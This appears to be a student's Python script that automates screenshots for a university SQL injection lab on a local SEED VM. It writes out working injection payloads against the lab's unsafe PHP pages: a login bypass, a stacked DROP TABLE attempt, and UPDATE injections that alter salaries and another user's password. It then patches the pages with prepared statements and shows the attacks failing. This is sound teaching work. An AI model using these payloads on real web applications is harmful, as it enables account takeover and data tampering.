# -*- coding: utf-8 -*-
"""
run_netsec_exp3.py —— 网络攻击与防御实验三（SQL 注入）截图
==========================================================

时间   : 2026-11-24
原因   : 老师要求每张截图都能查到日期与含学号后三位 161 的路径，原有截图提示符只有
         ``seed@VM:~``，补拍时统一把提示符改为 ``[日期] seed@VM:~/161/exp3$``。
结果   : screenshots/netsec3/ 下 9 张真实终端截图。

分阶段执行
----------
    python script/run_netsec_exp3.py task123   # 注入演示（未打补丁）
    python script/run_netsec_exp3.py patch     # 把两个 PHP 改写成 prepared statement
    python script/run_netsec_exp3.py task4     # 防护效果验证

说明
----
* 所有命令都在 ``/home/seed/161/exp3`` 下敲，提示符本身就带 161；
* 命令一律 ASCII，payload 用 URL 编码变量拼，避免引号把 shell 挂住。
"""
from __future__ import annotations

import os
import sys

_HERE = os.path.dirname(os.path.abspath(__file__))
_ROOT = os.path.dirname(_HERE)
sys.path.insert(0, _HERE)

import vmshot  # noqa: E402
from seed_sh import SSH  # noqa: E402

EXP = "/home/seed/161/exp3"
MYSQL = "docker exec mysql-10.9.0.6 mysql -uroot -pdees sqllab_users"
WWW = "/var/www/SQL_Injection"

def reset_db():
    """用镜像里的初始 SQL 重建 credential 表，保证每次演示的数据都是原始值。"""
    s = SSH()
    try:
        rc, out, err = s.run("docker exec mysql-10.9.0.6 sh -c "
                             "'mysql -uroot -pdees sqllab_users < "
                             "/docker-entrypoint-initdb.d/sqllab_users.sql' 2>&1", timeout=120)
        print("reset rc=%s %s" % (rc, (out or err).strip()[-200:]))
        print(s.run("%s -e 'select ID,Name,Salary,nickname from credential;' 2>/dev/null"
                    % MYSQL, timeout=60)[1])
    finally:
        s.close()


def task123():
    lab = vmshot.Lab(maximize=True, cwd=EXP)
    try:
        lab.zoom_to(1)

        # ---------- Task 1：熟悉 SQL ----------
        lab.run("clear", settle=0.5)
        lab.run("echo '== Task 1: rows in the credential table =='", settle=0.6)
        lab.run("%s -e 'select ID,Name,EID,Salary from credential;' 2>/dev/null" % MYSQL, settle=1.4)
        lab.run("%s -e \"select * from credential where Name='Alice'\\G\" 2>/dev/null | head -9"
                % MYSQL, settle=1.4)
        lab.shot("netsec3/01-task1-mysql")

        # ---------- Task 2.1：网页登录绕过 ----------
        lab.run("clear", settle=0.5)
        lab.run("echo '== Task 2.1: login bypass on the web page =='", settle=0.6)
        lab.run("echo 'payload in username field: Admin + quote + hash'", settle=0.6)
        lab.run('curl -sS "http://www.seed-server.com/unsafe_home.php?username=Admin%27%23&Password=x" '
                "-o /tmp/t21.html", settle=1.6)
        lab.run('grep -o "does not exist" /tmp/t21.html || echo "LOGIN OK (no  does not exist )"',
                settle=0.9)
        lab.run('echo -n "count of salary 400000 in returned page: "; grep -c "400000" /tmp/t21.html',
                settle=0.9)
        lab.shot("netsec3/02-task2-1-login-bypass")

        # ---------- Task 2.2：命令行注入 ----------
        lab.run("clear", settle=0.5)
        lab.run("echo '== Task 2.2: same injection from command line =='", settle=0.6)
        lab.run("P='Admin%27%23'", settle=0.6)
        lab.run('echo "URL-encoded payload: $P"', settle=0.6)
        lab.run('curl -sS "http://www.seed-server.com/unsafe_home.php?username=$P&Password=x" '
                "-o /tmp/t22.html", settle=1.6)
        lab.run('grep -o "<title>[^<]*</title>" /tmp/t22.html', settle=0.8)
        lab.run('echo -n "count of salary 400000: "; grep -c "400000" /tmp/t22.html', settle=0.9)
        lab.shot("netsec3/03-task2-2-curl")

        # ---------- Task 2.3：堆叠查询 ----------
        lab.run("clear", settle=0.5)
        lab.run("echo '== Task 2.3: try to append a DROP TABLE statement =='", settle=0.6)
        lab.run("Q='Admin%27%23%3B%20DROP%20TABLE%20credential%3B%23'", settle=0.6)
        lab.run('curl -sS "http://www.seed-server.com/unsafe_home.php?username=$Q&Password=x" '
                "-o /tmp/t23.html", settle=1.6)
        lab.run('echo -n "rows left in credential table: "', settle=0.6)
        lab.run("%s -e 'select count(*) from credential;' 2>/dev/null | tail -1" % MYSQL, settle=1.2)
        lab.shot("netsec3/04-task2-3-stacked")

        # ---------- Task 3.1：改自己的工资 ----------
        lab.run("clear", settle=0.5)
        lab.run("echo '== Task 3.1: UPDATE injection - raise my own salary =='", settle=0.6)
        lab.run('curl -sS -c /tmp/c3.txt "http://www.seed-server.com/unsafe_home.php?'
                'username=Alice&Password=seedalice" -o /dev/null', settle=1.3)
        lab.run('echo "before:"', settle=0.5)
        lab.run("%s -e 'select ID,Name,Salary from credential where ID=1;' 2>/dev/null" % MYSQL,
                settle=1.0)
        lab.run("P='%27%2C%20salary%3D99999%20where%20ID%3D1%3B%23'", settle=0.7)
        lab.run('echo "payload: $P"', settle=0.7)
        lab.run('curl -sS -b /tmp/c3.txt "http://www.seed-server.com/unsafe_edit_backend.php?'
                'NickName=$P&Email=&Address=&Password=&PhoneNumber=" -o /dev/null', settle=1.6)
        lab.run('echo "after:"', settle=0.5)
        lab.run("%s -e 'select ID,Name,Salary from credential where ID=1;' 2>/dev/null" % MYSQL,
                settle=1.0)
        lab.shot("netsec3/05-task3-1-own-salary")

        # ---------- Task 3.2：改 Boby 的工资 ----------
        lab.run("clear", settle=0.5)
        lab.run("echo '== Task 3.2: change Boby salary to 1 =='", settle=0.6)
        lab.run("P='%27%2C%20salary%3D1%20where%20Name%3D%27Boby%27%3B%23'", settle=0.7)
        lab.run('echo "payload: $P"', settle=0.7)
        lab.run('curl -sS -b /tmp/c3.txt "http://www.seed-server.com/unsafe_edit_backend.php?'
                'NickName=$P&Email=&Address=&Password=&PhoneNumber=" -o /dev/null', settle=1.6)
        lab.run("%s -e \"select ID,Name,Salary from credential where Name='Boby';\" 2>/dev/null"
                % MYSQL, settle=1.2)
        lab.shot("netsec3/06-task3-2-boby-salary")

        # ---------- Task 3.3：改 Boby 的密码 ----------
        lab.run("clear", settle=0.5)
        lab.run("echo '== Task 3.3: change Boby password to 161 =='", settle=0.6)
        lab.run('H=$(printf 161 | sha1sum | cut -d" " -f1); echo "sha1(161) = $H"', settle=0.8)
        lab.run("P='%27%2C%20Password%3D%27'$H'%27%20where%20Name%3D%27Boby%27%3B%23'", settle=0.8)
        lab.run('curl -sS -b /tmp/c3.txt "http://www.seed-server.com/unsafe_edit_backend.php?'
                'NickName=$P&Email=&Address=&Password=&PhoneNumber=" -o /dev/null', settle=1.6)
        lab.run('curl -sS "http://www.seed-server.com/unsafe_home.php?username=Boby&Password=161" '
                "-o /tmp/tboby.html", settle=1.6)
        lab.run('grep -o "does not exist" /tmp/tboby.html || '
                'echo "LOGIN OK as Boby with new password 161"', settle=0.9)
        lab.shot("netsec3/07-task3-3-boby-pwd")
    finally:
        lab.close()


def patch_php():
    """把两个 PHP 改写成 prepared statement 版本，放进容器并做语法检查。

    改写本身由 ``netsec_sources/patch_sqli_php.py`` 在 VM 内完成（只替换查询那一段），
    这里负责上传、执行、docker cp 与 php -l。
    """
    patcher = os.path.join(_HERE, "netsec_sources", "patch_sqli_php.py")
    s = SSH()
    try:
        s.put(patcher, "/tmp/patch_sqli_php.py")
        rc, out, err = s.run("python3 /tmp/patch_sqli_php.py", timeout=120)
        print(out.strip() or err.strip())
        s.run("docker exec www-10.9.0.5 cp %s/unsafe_home.php %s/unsafe_home.php.bak" % (WWW, WWW))
        s.run("docker exec www-10.9.0.5 cp %s/unsafe_edit_backend.php %s/unsafe_edit_backend.php.bak"
              % (WWW, WWW))
        for f in ("unsafe_home.php", "unsafe_edit_backend.php"):
            s.run("docker cp %s/php_safe/%s www-10.9.0.5:%s/%s" % (EXP, f, WWW, f), timeout=60)
        for f in ("unsafe_home.php", "unsafe_edit_backend.php"):
            rc, out, err = s.run("docker exec www-10.9.0.5 php -l %s/%s" % (WWW, f), timeout=60)
            print("php -l %s -> rc=%s %s %s" % (f, rc, out.strip(), err.strip()))
    finally:
        s.close()


def task4():
    """防护效果：同样的 payload 打 prepared statement 版本，全部失效。"""
    s = SSH()
    try:
        # 先把数据恢复，证明「不是数据变了，而是注入被挡住了」
        s.run("%s -e \"UPDATE credential SET Salary=20000 WHERE ID=1;\" 2>/dev/null" % MYSQL,
              timeout=60)
        s.close()

        lab = vmshot.Lab(maximize=True, cwd=EXP)
        try:
            lab.zoom_to(1)
            lab.run("clear", settle=0.5)
            lab.run("echo '== Task 4: the two PHP files are now prepared statements =='", settle=0.6)
            lab.run("docker exec www-10.9.0.5 grep -n 'prepare(' "
                    "%s/unsafe_home.php %s/unsafe_edit_backend.php | head -4" % (WWW, WWW), settle=1.3)
            lab.run("docker exec www-10.9.0.5 php -l %s/unsafe_home.php" % WWW, settle=1.1)
            lab.run("echo '-- same login bypass payload, now rejected --'", settle=0.6)
            lab.run('curl -sS "http://www.seed-server.com/unsafe_home.php?username=Admin%27%23&Password=x" '
                    "-o /tmp/t41.html", settle=1.6)
            lab.run('grep -o "does not exist" /tmp/t41.html || echo "STILL VULNERABLE"', settle=0.9)
            lab.run('echo -n "count of salary 400000: "; grep -c "400000" /tmp/t41.html || true',
                    settle=0.9)
            lab.shot("netsec3/08-task4-defense-login")

            lab.run("clear", settle=0.5)
            lab.run("echo '== Task 4: the UPDATE injection no longer works =='", settle=0.6)
            lab.run('curl -sS -c /tmp/c4.txt "http://www.seed-server.com/unsafe_home.php?'
                    'username=Alice&Password=seedalice" -o /dev/null', settle=1.3)
            lab.run("P='%27%2C%20salary%3D99999%20where%20ID%3D1%3B%23'", settle=0.7)
            lab.run('curl -sS -b /tmp/c4.txt "http://www.seed-server.com/unsafe_edit_backend.php?'
                    'NickName=$P&Email=&Address=&Password=&PhoneNumber=" -o /dev/null', settle=1.6)
            lab.run('echo "Alice salary after the attack:"', settle=0.5)
            lab.run("%s -e 'select ID,Name,Salary,nickname from credential where ID=1;' 2>/dev/null"
                    % MYSQL, settle=1.2)
            lab.shot("netsec3/09-task4-defense-update")
        finally:
            lab.close()
    finally:
        s.close()


def main():
    os.makedirs(os.path.join(_ROOT, "screenshots", "netsec3"), exist_ok=True)
    step = (sys.argv[1] if len(sys.argv) > 1 else "all").lower()
    if step in ("reset",):
        reset_db()
        return
    if step in ("task123", "all"):
        reset_db()
        task123()
    if step in ("patch", "all"):
        patch_php()
    if step in ("task4", "all"):
        task4()
    print("[done] exp3 %s" % step)


if __name__ == "__main__":
    main()
